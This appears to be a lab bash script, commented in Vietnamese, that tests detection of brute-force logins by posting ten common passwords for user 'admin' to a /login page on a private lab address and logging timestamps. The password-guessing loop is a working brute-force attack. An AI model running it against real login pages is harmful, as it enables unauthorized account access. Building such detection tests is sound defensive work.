#!/usr/bin/env bash
# Kịch bản 3 (KB3 - Dự phòng CLI): Kiểm thử phát hiện Brute-Force đăng nhập /login trên Website (chỉ dùng trong lab).
# Thực hành chính thực hiện bằng Burp Suite Intruder trên Kali; script này dùng để kiểm thử nhanh qua CLI.
# Dùng: ./kb3_web_bruteforce.sh [IP_Target]
set -u
TARGET="${1:-192.168.122.101}"
LOG="${HOME}/attack_timestamps.txt"
stamp() { echo "$(date -Iseconds) | $1" | tee -a "$LOG"; }

PASSWORDS=(
  "123456"
  "admin"
  "password"
  "admin123"
  "qwerty"
  "12345678"
  "letmein"
  "root2026"
  "123456789"
  "P@ssw0rd"
)

echo ">>> [KB3] Bắt đầu thử ${#PASSWORDS[@]} mật khẩu sai vào http://$TARGET/login (user=admin) ..."
stamp "KB3_BEGIN web_bruteforce target=$TARGET"
for pw in "${PASSWORDS[@]}"; do
  code=$(curl -s -m 5 -o /dev/null -w "%{http_code}" -X POST \
    -d "username=admin&password=$pw" \
    "http://$TARGET/login" || echo "000")
  echo "  POST /login (user=admin, pass=$pw) -> HTTP $code"
done
stamp "KB3_END web_bruteforce target=$TARGET"
echo ">>> [KB3] Hoàn tất."
